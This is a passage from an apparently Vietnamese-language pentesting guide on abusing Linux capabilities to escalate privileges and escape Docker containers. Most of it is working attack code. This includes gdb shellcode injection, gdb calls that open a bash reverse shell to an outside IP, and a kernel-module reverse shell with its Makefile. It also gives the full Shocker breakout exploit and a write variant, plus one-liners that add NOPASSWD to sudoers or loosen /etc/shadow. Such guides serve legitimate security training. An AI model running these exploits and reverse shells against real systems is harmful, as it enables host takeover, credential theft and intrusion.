		chunks += f"{byte:02x}"

	print(f"set {{long}}($rip+{i}) = {chunks}")
```

Gỡ lỗi một tiến trình root bằng gdb và sao chép-dán các dòng gdb đã tạo trước đó:

```bash
# Let's write the commands to a file
echo 'set {long}($rip+0) = 0x296a909090909090
set {long}($rip+8) = 0x5e016a5f026a9958
set {long}($rip+16) = 0x0002b9489748050f
set {long}($rip+24) = 0x48510b0e0a0a2923
set {long}($rip+32) = 0x582a6a5a106ae689
set {long}($rip+40) = 0xceff485e036a050f
set {long}($rip+48) = 0x6af675050f58216a
set {long}($rip+56) = 0x69622fbb4899583b
set {long}($rip+64) = 0x8948530068732f6e
set {long}($rip+72) = 0x050fe689485752e7
c' > commands.gdb
# In this case there was a sleep run by root
## NOTE that the process you abuse will die after the shellcode
/usr/bin/gdb -p $(pgrep sleep)
[...]
(gdb) source commands.gdb
Continuing.
process 207009 is executing new program: /usr/bin/dash
[...]
```

**Ví dụ với môi trường (thoát khỏi Docker) - Một cách lạm dụng gdb khác**

Nếu đã cài **GDB** (hoặc bạn có thể cài bằng `apk add gdb` hay `apt install gdb`, chẳng hạn), bạn có thể **gỡ lỗi một tiến trình máy chủ đang hiển thị** và khiến tiến trình đó gọi hàm `system`. Việc này cần `CAP_SYS_PTRACE` có hiệu lực trong namespace người dùng của tiến trình đích và khả năng nhìn thấy các tiến trình PID của máy chủ; việc này **không** yêu cầu `CAP_SYS_ADMIN`. Yama, trạng thái không thể kết xuất bộ nhớ, seccomp và chính sách LSM vẫn có thể chặn việc gắn vào tiến trình.

```bash
gdb -p 1234
(gdb) call (void)system("ls")
(gdb) call (void)system("sleep 5")
(gdb) call (void)system("bash -c 'bash -i >& /dev/tcp/192.168.115.135/5656 0>&1'")
```

Bạn sẽ không thấy đầu ra của lệnh đã thực thi, nhưng lệnh sẽ được tiến trình đó thực thi (vì vậy hãy lấy một reverse shell).

> [!WARNING]
> Nếu gặp lỗi "No symbol "system" in current context." (Không có ký hiệu "system" trong ngữ cảnh hiện tại), hãy xem ví dụ trước đó về cách nạp shellcode vào chương trình thông qua gdb.

**Ví dụ với môi trường (thoát khỏi Docker) - Tiêm Shellcode**

Bạn có thể kiểm tra các capability được bật bên trong container Docker bằng cách dùng:

```bash
capsh --print
Current: = cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_sys_ptrace,cap_mknod,cap_audit_write,cap_setfcap+ep
Bounding set =cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_sys_ptrace,cap_mknod,cap_audit_write,cap_setfcap
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root
```

Liệt kê **các tiến trình** đang chạy trên **máy chủ** `ps -eaf`

1. Lấy **kiến trúc** `uname -m`
2. Tìm **shellcode** phù hợp với kiến trúc ([https://www.exploit-db.com/exploits/41128](https://www.exploit-db.com/exploits/41128))
3. Tìm **chương trình** để **tiêm** **shellcode** vào bộ nhớ của một tiến trình ([https://github.com/0x00pf/0x00sec_code/blob/master/mem_inject/infect.c](https://github.com/0x00pf/0x00sec_code/blob/master/mem_inject/infect.c))
4. **Sửa đổi** **shellcode** bên trong chương trình rồi **biên dịch** chương trình `gcc inject.c -o inject`
5. **Tiêm** shellcode rồi lấy **shell**: `./inject 299; nc 172.17.0.1 5600`

## CAP_SYS_MODULE

**[`CAP_SYS_MODULE`](https://man7.org/linux/man-pages/man7/capabilities.7.html)** cho phép một tiến trình **nạp và gỡ bỏ các mô-đun kernel (các lời gọi hệ thống `init_module(2)`, `finit_module(2)` và `delete_module(2)`)**, qua đó cho phép truy cập trực tiếp vào các hoạt động cốt lõi của kernel. Capability này tiềm ẩn rủi ro bảo mật nghiêm trọng vì việc nạp mô-đun có thể thay đổi hành vi của kernel và phá vỡ ranh giới cô lập.<sup>[[6]](#references)[[14]](#references)</sup>
Trong một container Linux thông thường chạy bằng root, điều này nhắm đến **kernel dùng chung của máy chủ** và do đó cho phép thoát trực tiếp khỏi container. Capability này phải có hiệu lực trong user namespace ban đầu, vì việc nạp mô-đun không được phân tách theo namespace. Môi trường chạy dùng kernel ở userspace hoặc được cô lập bằng máy ảo, chẳng hạn như gVisor, Kata hoặc Hyper-V, sẽ thay đổi ranh giới kernel nào có thể truy cập được. Việc nạp mô-đun vẫn có thể bị chặn bởi `modules_disabled`, chế độ khóa kernel, cơ chế bắt buộc xác minh chữ ký, seccomp hoặc LSM.<sup>[[14]](#references)</sup>

**Ví dụ với tệp nhị phân**

Trong ví dụ sau, tệp nhị phân **`python`** có capability này.

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.7 = cap_sys_module+ep
```

Theo mặc định, lệnh **`modprobe`** kiểm tra danh sách phụ thuộc và các tệp ánh xạ trong thư mục **`/lib/modules/$(uname -r)`**.\
Để lợi dụng điều này, hãy tạo một thư mục **lib/modules** giả:

```bash
mkdir lib/modules -p
cp -a /lib/modules/5.0.0-20-generic/ lib/modules/$(uname -r)
```

Sau đó, **biên dịch mô-đun kernel (bạn có thể tìm thấy 2 ví dụ bên dưới) rồi sao chép** mô-đun đó vào thư mục này:

```bash
cp reverse-shell.ko lib/modules/$(uname -r)/
```

Cuối cùng, thực thi đoạn mã python cần thiết để nạp mô-đun kernel này:

```python
import kmod
km = kmod.Kmod()
km.set_mod_dir("/path/to/fake/lib/modules/5.0.0-20-generic/")
km.modprobe("reverse-shell")
```

**Ví dụ 2 với tệp nhị phân**

Trong ví dụ sau, tệp nhị phân **`kmod`** có capability này.

```bash
getcap -r / 2>/dev/null
/bin/kmod = cap_sys_module+ep
```

Điều này có nghĩa là có thể dùng lệnh **`insmod`** để nạp một mô-đun kernel. Hãy làm theo ví dụ bên dưới để tạo **shell ngược** bằng cách lạm dụng đặc quyền này.

**Ví dụ với môi trường (thoát khỏi Docker)**

Bạn có thể kiểm tra các capability được bật bên trong container Docker bằng lệnh:

```bash
capsh --print
Current: = cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_module,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap+ep
Bounding set =cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_module,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root)
```

Trong kết quả đầu ra trước đó, bạn có thể thấy capability **SYS_MODULE** đã được bật.<sup>[[14]](#references)</sup>

**Tạo** **mô-đun kernel** để thực thi shell ngược và **Makefile** để **biên dịch** mô-đun:

```c:reverse-shell.c
#include <linux/kmod.h>
#include <linux/module.h>
MODULE_LICENSE("GPL");
MODULE_AUTHOR("AttackDefense");
MODULE_DESCRIPTION("LKM reverse shell module");
MODULE_VERSION("1.0");

char* argv[] = {"/bin/bash","-c","bash -i >& /dev/tcp/10.10.14.8/4444 0>&1", NULL};
static char* envp[] = {"PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin", NULL };

// call_usermodehelper function is used to create user mode processes from kernel space
static int __init reverse_shell_init(void) {
    return call_usermodehelper(argv[0], argv, envp, UMH_WAIT_EXEC);
}

static void __exit reverse_shell_exit(void) {
    printk(KERN_INFO "Exiting\n");
}

module_init(reverse_shell_init);
module_exit(reverse_shell_exit);
```

```bash:Makefile
obj-m +=reverse-shell.o

all:
    make -C /lib/modules/$(shell uname -r)/build M=$(PWD) modules

clean:
    make -C /lib/modules/$(shell uname -r)/build M=$(PWD) clean
```

> [!WARNING]
> Ký tự trống trước mỗi từ trong Makefile **phải là ký tự tab, không phải dấu cách**!

Chạy `make` để biên dịch.

```bash
Make[1]: *** /lib/modules/5.10.0-kali7-amd64/build: No such file or directory.  Stop.

sudo apt update
sudo apt full-upgrade
```

Cuối cùng, chạy `nc` trong một shell, rồi **nạp mô-đun** từ một shell khác để bắt shell trong tiến trình nc:

```bash
#Shell 1
nc -lvnp 4444

#Shell 2
insmod reverse-shell.ko #Launch the reverse shell
```

**Mã của kỹ thuật này được sao chép từ phòng thí nghiệm “Abusing SYS_MODULE Capability” của** [**https://www.pentesteracademy.com/**](https://www.pentesteracademy.com).<sup>[[1]](#references)</sup>

Có thể tìm thấy một ví dụ khác về kỹ thuật này tại [https://www.cyberark.com/resources/threat-research-blog/how-i-hacked-play-with-docker-and-remotely-ran-code-on-the-host](https://www.cyberark.com/resources/threat-research-blog/how-i-hacked-play-with-docker-and-remotely-ran-code-on-the-host)

## CAP_DAC_READ_SEARCH

[**CAP_DAC_READ_SEARCH**](https://man7.org/linux/man-pages/man7/capabilities.7.html) cho phép một tiến trình **bỏ qua quyền đọc tệp và quyền đọc, thực thi thư mục**. Capability này cũng cho phép dùng `open_by_handle_at(2)`, hàm diễn giải một handle tệp hợp lệ dựa trên một bộ mô tả tệp mount của cùng hệ thống tệp đã được mount. Nó không tự động làm lộ mọi tệp nằm ngoài không gian tên mount của tiến trình. Để thoát khỏi container bằng handle tệp, còn cần tham chiếu đến hệ thống tệp có liên quan trên máy chủ, các handle hợp lệ hoặc có thể dò tìm, hệ thống tệp và bố cục lưu trữ tương thích, đồng thời không bị runtime hoặc LSM chặn. Kỹ thuật “Shocker” lịch sử của Docker đã chứng minh sự kết hợp như vậy trong các bố cục dễ bị ảnh hưởng, như được phân tích [tại đây](https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3).<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>
**Điều này có nghĩa là bạn có thể bỏ qua các bước kiểm tra quyền đọc tệp và quyền đọc/thực thi thư mục**.<sup>[[14]](#references)</sup>

Với một **tệp thực thi tùy chỉnh** có capability này, hãy kiểm tra nội dung nó đọc và trả về cho bên gọi. Một công cụ hỗ trợ quét tệp, nhận đường dẫn tệp được bảo vệ và độ dài tiền tố do bên gọi chọn, rồi tiết lộ toàn bộ giá trị băm của tiền tố đó, có thể đóng vai trò như một oracle đọc tệp: sau khi khôi phục `n-1` byte đầu tiên, hãy so sánh giá trị băm ứng viên cho từng byte tiếp theo có thể có với giá trị băm mà công cụ trả về cho độ dài `n`. Điều này không phụ thuộc vào việc tìm ra va chạm mật mã hay cụ thể là MD5; nó phụ thuộc vào các truy vấn lặp lại với độ dài do người dùng chọn và các giá trị băm hiển thị, có tính xác định. Giá trị băm của toàn bộ tệp, nếu không kiểm soát được tiền tố, không chứng minh được cùng một cách thức. Hãy xác nhận rằng bên gọi có thể thực thi công cụ hỗ trợ, capability của tệp có hiệu lực, đường dẫn đã chọn có thể truy cập trong không gian tên mount của công cụ, và hành vi đầu vào/đầu ra đó thực sự tồn tại. Đừng chạy một công cụ hỗ trợ có đặc quyền nhưng không rõ nguồn gốc chỉ để kiểm tra điều này trong quá trình liệt kê thụ động.

**Ví dụ với tệp nhị phân**

Tệp nhị phân có thể đọc các tệp mà nó truy cập được trong những không gian tên của mình. Vì vậy, nếu một tệp như `tar` có khả năng này, nó có thể đọc tệp shadow:

```bash
cd /etc
tar -czf /tmp/shadow.tar.gz shadow #Compress show file in /tmp
cd /tmp
tar -cxf shadow.tar.gz
```

**Ví dụ với tệp nhị phân 2**

Trong trường hợp này, giả sử tệp nhị phân **`python`** có khả năng này. Để liệt kê các tệp trong thư mục gốc, bạn có thể chạy:

```python
import os
for r, d, f in os.walk('/root'):
    for filename in f:
        print(filename)
```

Để đọc một tệp, bạn có thể chạy:

```python
print(open("/etc/shadow", "r").read())
```

**Ví dụ trong môi trường (thoát khỏi Docker)**

Bạn có thể kiểm tra các capability đã bật bên trong container Docker bằng lệnh `capsh --print`.<sup>[[14]](#references)[[26]](#references)</sup>

```
capsh --print
Current: = cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap+ep
Bounding set =cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root)
```

Trong kết quả ở trên, bạn có thể thấy capability **DAC_READ_SEARCH** được bật. Capability này bỏ qua các bước kiểm tra DAC khi đọc/tìm kiếm và cho phép gọi `open_by_handle_at(2)`; bản thân nó không phải là capability gỡ lỗi tiến trình.<sup>[[14]](#references)</sup>

Bạn có thể tìm hiểu cách hoạt động của exploit sau tại [https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3](https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3), nhưng tóm lại, **CAP_DAC_READ_SEARCH** cho phép duyệt hệ thống tệp mà không cần kiểm tra quyền và gọi `open_by_handle_at(2)`; nhờ đó, có thể truy cập các tệp do tiến trình khác mở nếu có thể truy cập các namespace và điểm gắn kết liên quan.<sup>[[13]](#references)[[14]](#references)</sup>

Có thể tìm thấy exploit gốc lợi dụng các quyền này để đọc tệp từ máy chủ tại đây: [http://stealth.openwall.net/xSports/shocker.c](http://stealth.openwall.net/xSports/shocker.c); phiên bản sau đã được **chỉnh sửa để cho phép bạn truyền tệp cần đọc làm đối số đầu tiên và ghi kết quả ra một tệp**.<sup>[[12]](#references)</sup>

```c
#include <stdio.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <errno.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <dirent.h>
#include <stdint.h>

// gcc shocker.c -o shocker
// ./socker /etc/shadow shadow #Read /etc/shadow from host and save result in shadow file in current dir

struct my_file_handle {
    unsigned int handle_bytes;
    int handle_type;
    unsigned char f_handle[8];
};

void die(const char *msg)
{
    perror(msg);
    exit(errno);
}

void dump_handle(const struct my_file_handle *h)
{
    fprintf(stderr,"[*] #=%d, %d, char nh[] = {", h->handle_bytes,
    h->handle_type);
    for (int i = 0; i < h->handle_bytes; ++i) {
        fprintf(stderr,"0x%02x", h->f_handle[i]);
        if ((i + 1) % 20 == 0)
        fprintf(stderr,"\n");
        if (i < h->handle_bytes - 1)
        fprintf(stderr,", ");
    }
    fprintf(stderr,"};\n");
}

int find_handle(int bfd, const char *path, const struct my_file_handle *ih, struct my_file_handle
*oh)
{
    int fd;
    uint32_t ino = 0;
    struct my_file_handle outh = {
    .handle_bytes = 8,
    .handle_type = 1
    };
    DIR *dir = NULL;
    struct dirent *de = NULL;
    path = strchr(path, '/');
    // recursion stops if path has been resolved
    if (!path) {
        memcpy(oh->f_handle, ih->f_handle, sizeof(oh->f_handle));
        oh->handle_type = 1;
        oh->handle_bytes = 8;
        return 1;
    }

    ++path;
    fprintf(stderr, "[*] Resolving '%s'\n", path);
    if ((fd = open_by_handle_at(bfd, (struct file_handle *)ih, O_RDONLY)) < 0)
        die("[-] open_by_handle_at");
    if ((dir = fdopendir(fd)) == NULL)
        die("[-] fdopendir");
    for (;;) {
        de = readdir(dir);
        if (!de)
        break;
        fprintf(stderr, "[*] Found %s\n", de->d_name);
        if (strncmp(de->d_name, path, strlen(de->d_name)) == 0) {
            fprintf(stderr, "[+] Match: %s ino=%d\n", de->d_name, (int)de->d_ino);
            ino = de->d_ino;
            break;
        }
    }

    fprintf(stderr, "[*] Brute forcing remaining 32bit. This can take a while...\n");
    if (de) {
        for (uint32_t i = 0; i < 0xffffffff; ++i) {
            outh.handle_bytes = 8;
            outh.handle_type = 1;
            memcpy(outh.f_handle, &ino, sizeof(ino));
            memcpy(outh.f_handle + 4, &i, sizeof(i));
            if ((i % (1<<20)) == 0)
                fprintf(stderr, "[*] (%s) Trying: 0x%08x\n", de->d_name, i);
            if (open_by_handle_at(bfd, (struct file_handle *)&outh, 0) > 0) {
                closedir(dir);
                close(fd);
                dump_handle(&outh);
                return find_handle(bfd, path, &outh, oh);
            }
        }
    }
    closedir(dir);
    close(fd);
    return 0;
}


int main(int argc,char* argv[] )
{
    char buf[0x1000];
    int fd1, fd2;
    struct my_file_handle h;
    struct my_file_handle root_h = {
        .handle_bytes = 8,
        .handle_type = 1,
        .f_handle = {0x02, 0, 0, 0, 0, 0, 0, 0}
    };

    fprintf(stderr, "[***] docker VMM-container breakout Po(C) 2014 [***]\n"
    "[***] The tea from the 90's kicks your sekurity again. [***]\n"
    "[***] If you have pending sec consulting, I'll happily [***]\n"
    "[***] forward to my friends who drink secury-tea too! [***]\n\n<enter>\n");

    read(0, buf, 1);

    // get a FS reference from something mounted in from outside
    if ((fd1 = open("/etc/hostname", O_RDONLY)) < 0)
        die("[-] open");

    if (find_handle(fd1, argv[1], &root_h, &h) <= 0)
        die("[-] Cannot find valid handle!");

    fprintf(stderr, "[!] Got a final handle!\n");
    dump_handle(&h);

    if ((fd2 = open_by_handle_at(fd1, (struct file_handle *)&h, O_RDONLY)) < 0)
        die("[-] open_by_handle");

    memset(buf, 0, sizeof(buf));
    if (read(fd2, buf, sizeof(buf) - 1) < 0)
        die("[-] read");

    printf("Success!!\n");

    FILE *fptr;
    fptr = fopen(argv[2], "w");
    fprintf(fptr,"%s", buf);
    fclose(fptr);

    close(fd2); close(fd1);

    return 0;
}
```

> [!WARNING]
> Exploit cần tìm một con trỏ đến thứ gì đó được gắn kết trên máy chủ. Exploit gốc dùng tệp /.dockerinit, còn phiên bản đã chỉnh sửa này dùng /etc/hostname. Nếu exploit không hoạt động, có thể bạn cần đặt một tệp khác. Để tìm tệp được gắn kết trên máy chủ, chỉ cần chạy lệnh mount:

![CAP SYS MODULE - CAP DAC READ SEARCH: Exploit cần tìm một con trỏ đến thứ gì đó được gắn kết trên máy chủ. Exploit gốc dùng tệp /.dockerinit, còn phiên bản đã chỉnh sửa này dùng...](<../../images/image (407) (1).png>)

**Mã của kỹ thuật này được sao chép từ bài thực hành “Lạm dụng capability DAC_READ_SEARCH” tại** [**https://www.pentesteracademy.com/**](https://www.pentesteracademy.com).<sup>[[1]](#references)</sup>


## CAP_DAC_OVERRIDE

**Capability này bỏ qua các bước kiểm tra quyền đọc và ghi tệp cũng như hầu hết các bước kiểm tra quyền thực thi**; để thực thi một tệp thông thường, vẫn cần có ít nhất một bit thực thi được đặt. Capability này không ghi đè trạng thái chỉ đọc của điểm gắn kết, trạng thái bất biến hoặc lệnh từ chối của LSM.<sup>[[14]](#references)</sup>

Tìm các tệp có thể đọc hoặc ghi nhờ quyền thành viên trong một nhóm đặc quyền; mục tiêu hữu ích tùy thuộc vào chủ sở hữu và các bit quyền của mục tiêu.<sup>[[14]](#references)</sup>

**Ví dụ với tệp nhị phân**

Trong ví dụ này, vim có capability này, nên bạn có thể sửa bất kỳ tệp nào như _passwd_, _sudoers_ hoặc _shadow_:

```bash
getcap -r / 2>/dev/null
/usr/bin/vim = cap_dac_override+ep

vim /etc/sudoers #To overwrite it
```

**Ví dụ với tệp nhị phân 2**

Trong ví dụ này, tệp nhị phân **`python`** sẽ có capability này. Bạn có thể dùng python để ghi đè bất kỳ tệp nào:

```python
file=open("/etc/sudoers","a")
file.write("yourusername ALL=(ALL) NOPASSWD:ALL")
file.close()
```

**Ví dụ về môi trường + CAP_DAC_READ_SEARCH (thoát khỏi Docker)**

`CAP_DAC_READ_SEARCH` cho phép gọi `open_by_handle_at(2)`, nhưng **không** bỏ qua các bước kiểm tra quyền ghi. Để ghi thông qua một handle đã được phân giải, tiến trình còn cần quyền ghi theo UID/GID hệ thống tệp hiệu lực hoặc ACL của nó, hoặc cần `CAP_DAC_OVERRIDE`. Tham chiếu hệ thống tệp liên quan trên máy chủ, các handle tệp được hỗ trợ, điểm gắn kết có thể ghi và chính sách của runtime/LSM cũng phải cho phép thao tác này. Kiểm tra các capability và danh tính hiệu lực; riêng từng capability đều không chứng minh được rằng có thể ghi vào mục tiêu trên máy chủ. Xem [capabilities(7)](https://man7.org/linux/man-pages/man7/capabilities.7.html) và [open_by_handle_at(2)](https://man7.org/linux/man-pages/man2/open_by_handle_at.2.html).<sup>[[14]](#references)[[26]](#references)</sup>

Trước tiên, hãy đọc phần trước về [**lạm dụng capability DAC_READ_SEARCH để đọc tùy ý các tệp**](linux-capabilities.md#cap_dac_read_search) trên máy chủ và **biên dịch** mã khai thác.\
Mẫu lịch sử sau đây thử mở một tệp đã được phân giải với `O_RDWR`; thao tác chỉ thành công khi đáp ứng các điều kiện trước đó về hệ thống tệp và quyền ghi:

```c
#include <stdio.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <errno.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <dirent.h>
#include <stdint.h>

// gcc shocker_write.c -o shocker_write
// ./shocker_write /etc/passwd passwd

struct my_file_handle {
  unsigned int handle_bytes;
  int handle_type;
  unsigned char f_handle[8];
};
void die(const char * msg) {
  perror(msg);
  exit(errno);
}
void dump_handle(const struct my_file_handle * h) {
  fprintf(stderr, "[*] #=%d, %d, char nh[] = {", h -> handle_bytes,
    h -> handle_type);
  for (int i = 0; i < h -> handle_bytes; ++i) {
    fprintf(stderr, "0x%02x", h -> f_handle[i]);
    if ((i + 1) % 20 == 0)
      fprintf(stderr, "\n");
    if (i < h -> handle_bytes - 1)
      fprintf(stderr, ", ");
  }
  fprintf(stderr, "};\n");
}
int find_handle(int bfd, const char *path, const struct my_file_handle *ih, struct my_file_handle *oh)
{
  int fd;
  uint32_t ino = 0;
  struct my_file_handle outh = {
    .handle_bytes = 8,
    .handle_type = 1
  };
  DIR * dir = NULL;
  struct dirent * de = NULL;
  path = strchr(path, '/');
  // recursion stops if path has been resolved
  if (!path) {
    memcpy(oh -> f_handle, ih -> f_handle, sizeof(oh -> f_handle));
    oh -> handle_type = 1;
    oh -> handle_bytes = 8;
    return 1;
  }
  ++path;
  fprintf(stderr, "[*] Resolving '%s'\n", path);
  if ((fd = open_by_handle_at(bfd, (struct file_handle * ) ih, O_RDONLY)) < 0)
    die("[-] open_by_handle_at");
  if ((dir = fdopendir(fd)) == NULL)
    die("[-] fdopendir");
  for (;;) {
    de = readdir(dir);
    if (!de)
      break;
    fprintf(stderr, "[*] Found %s\n", de -> d_name);
    if (strncmp(de -> d_name, path, strlen(de -> d_name)) == 0) {
      fprintf(stderr, "[+] Match: %s ino=%d\n", de -> d_name, (int) de -> d_ino);
      ino = de -> d_ino;
      break;
    }
  }
  fprintf(stderr, "[*] Brute forcing remaining 32bit. This can take a while...\n");
  if (de) {
    for (uint32_t i = 0; i < 0xffffffff; ++i) {
      outh.handle_bytes = 8;
      outh.handle_type = 1;
      memcpy(outh.f_handle, & ino, sizeof(ino));
      memcpy(outh.f_handle + 4, & i, sizeof(i));
      if ((i % (1 << 20)) == 0)
        fprintf(stderr, "[*] (%s) Trying: 0x%08x\n", de -> d_name, i);
      if (open_by_handle_at(bfd, (struct file_handle * ) & outh, 0) > 0) {
        closedir(dir);
        close(fd);
        dump_handle( & outh);
        return find_handle(bfd, path, & outh, oh);
      }
    }
  }
  closedir(dir);
  close(fd);
  return 0;
}
int main(int argc, char * argv[]) {
  char buf[0x1000];
  int fd1, fd2;
  struct my_file_handle h;
  struct my_file_handle root_h = {
    .handle_bytes = 8,
    .handle_type = 1,
    .f_handle = {
      0x02,
      0,
      0,
      0,
      0,
      0,
      0,
      0
    }
  };
  fprintf(stderr, "[***] docker VMM-container breakout Po(C) 2014 [***]\n"
    "[***] The tea from the 90's kicks your sekurity again. [***]\n"
    "[***] If you have pending sec consulting, I'll happily [***]\n"
    "[***] forward to my friends who drink secury-tea too! [***]\n\n<enter>\n");
  read(0, buf, 1);
  // get a FS reference from something mounted in from outside
  if ((fd1 = open("/etc/hostname", O_RDONLY)) < 0)
    die("[-] open");
  if (find_handle(fd1, argv[1], & root_h, & h) <= 0)
    die("[-] Cannot find valid handle!");
  fprintf(stderr, "[!] Got a final handle!\n");
  dump_handle( & h);
  if ((fd2 = open_by_handle_at(fd1, (struct file_handle * ) & h, O_RDWR)) < 0)
    die("[-] open_by_handle");
  char * line = NULL;
  size_t len = 0;
  FILE * fptr;
  ssize_t read;
  fptr = fopen(argv[2], "r");
  while ((read = getline( & line, & len, fptr)) != -1) {
    write(fd2, line, read);
  }
  printf("Success!!\n");
  close(fd2);
  close(fd1);
  return 0;
}
```

Để thoát khỏi container Docker, bạn có thể **tải xuống** các tệp `/etc/shadow` và `/etc/passwd` từ máy chủ, **thêm** một **người dùng mới** vào đó, và dùng **`shocker_write`** để ghi đè chúng. Sau đó, **truy cập** qua **ssh**.

**Mã của kỹ thuật này được sao chép từ phòng thực hành “Lạm dụng capability DAC_OVERRIDE” tại** [**https://www.pentesteracademy.com**](https://www.pentesteracademy.com).<sup>[[1]](#references)</sup>

## CAP_CHOWN

**Capability này cho phép một tiến trình thay đổi quyền sở hữu tệp**.<sup>[[14]](#references)</sup>

**Ví dụ với tệp nhị phân**

Giả sử tệp nhị phân **`python`** có capability này; bạn có thể đổi chủ sở hữu của một tệp như **`shadow`**, sau đó dùng quyền truy cập có được để sửa đổi tệp nếu các quyền khác cho phép:

```bash
python -c 'import os;os.chown("/etc/shadow",1000,1000)'
```

Hoặc dùng tệp nhị phân **`ruby`** có capability này:

```bash
ruby -e 'require "fileutils"; FileUtils.chown(1000, 1000, "/etc/shadow")'
```

## CAP_FOWNER

**Capability này bỏ qua các bước kiểm tra quyền sở hữu đối với nhiều thao tác trên tệp, bao gồm cả việc thay đổi quyền**.<sup>[[14]](#references)</sup>

**Ví dụ với tệp nhị phân**

Nếu python có capability này, bạn có thể sửa quyền của tệp shadow, **đổi mật khẩu root** và leo thang đặc quyền:

```bash
python -c 'import os; os.chmod("/etc/shadow", 0o666)'
```

### CAP_SETUID

**Capability này cho phép một tiến trình thay đổi ID người dùng hiệu lực, tùy thuộc vào các quy tắc về thông tin xác thực và capability do kernel thực thi**.<sup>[[14]](#references)</sup>

**Ví dụ với tệp nhị phân**

Nếu python có **capability** này, bạn có thể dễ dàng lạm dụng nó để leo thang đặc quyền lên root:

```python
import os
os.setuid(0)
os.system("/bin/bash")
```

**Một cách khác:**

```python
import os
import prctl
#add the capability to the effective set
prctl.cap_effective.setuid = True
os.setuid(0)
os.system("/bin/bash")
```

Đối với một tệp thực thi **tùy chỉnh** có `CAP_SETUID` hiệu lực, hãy kiểm tra luồng thực thi có thể đi tới thay vì cho rằng chỉ riêng capability này đã cấp quyền mở shell. Văn bản do bên gọi kiểm soát được truyền làm *chuỗi định dạng* cho [`printf`](https://man7.org/linux/man-pages/man3/printf.3.html) có thể làm lộ hoặc thay đổi bộ nhớ tiến trình; để chuyển đặc quyền hữu ích vẫn cần có lời gọi dễ bị khai thác, đầu vào có thể kiểm soát và một hành động tiếp theo sau `setuid(0)`. Nếu hành động đó khởi chạy một chương trình trợ giúp bên ngoài bằng tên, hãy xác minh danh tính hiệu lực tại thời điểm khởi chạy, `PATH` thực tế và liệu thư mục được tìm kiếm trước đó có thể được bên gọi ghi và truy cập hay không. Capability tệp không có hiệu lực, `no_new_privs`, đường dẫn cố định tới chương trình trợ giúp đáng tin cậy hoặc nhánh mã không thể đi tới đều làm thay đổi kết quả. Hãy xem xét tệp nhị phân hoặc mã nguồn sẵn có khi ngoại tuyến; không chạy chương trình trợ giúp đặc quyền đáng ngờ trong quá trình liệt kê thông thường.

## CAP_SETGID

**Capability này cho phép một tiến trình thay đổi ID nhóm hiệu lực, tùy thuộc vào các quy tắc về thông tin xác thực và capability do kernel thực thi**.<sup>[[14]](#references)</sup>

Có rất nhiều tệp bạn có thể **ghi đè để leo thang đặc quyền,** [**bạn có thể tham khảo ý tưởng tại đây**](../processes-crontab-systemd-dbus/payloads-to-execute.md#overwriting-a-file-to-escalate-privileges).

**Ví dụ với tệp nhị phân**

Trong trường hợp này, bạn nên tìm các tệp thú vị mà một nhóm có thể đọc, vì bạn có thể mạo danh bất kỳ nhóm nào:

```bash
#Find every file writable by a group
find / -perm /g=w -exec ls -lLd {} \; 2>/dev/null
#Find every file writable by a group in /etc with a maxpath of 1
find /etc -maxdepth 1 -perm /g=w -exec ls -lLd {} \; 2>/dev/null
#Find every file readable by a group in /etc with a maxpath of 1
find /etc -maxdepth 1 -perm /g=r -exec ls -lLd {} \; 2>/dev/null
```

Khi đã tìm được tệp có thể lợi dụng (bằng cách đọc hoặc ghi) để leo thang đặc quyền, bạn có thể **mở shell dưới danh nghĩa nhóm đáng chú ý** bằng cách:

```python
import os
os.setgid(42)
os.system("/bin/bash")
```

Trong trường hợp này, nhóm shadow đã bị mạo danh nên bạn có thể đọc tệp `/etc/shadow`:

```bash
cat /etc/shadow
```

### <span class="translation-source-anchor" id="combined-chain-cap_setgid--cap_chown"></span>Chuỗi kết hợp: CAP_SETGID + CAP_CHOWN

Khi cả hai capability đều có sẵn trong cùng một chương trình hỗ trợ, một chuỗi thao tác thực tế là:

1. Chuyển EGID sang `shadow` (hoặc một nhóm đặc quyền khác).
2. Dùng `chown` trên `/etc/shadow` để đặt UID của bạn, đồng thời giữ nhóm là `shadow`.
3. Đọc một hàm băm mục tiêu rồi bẻ khóa hoặc chuyển hướng.

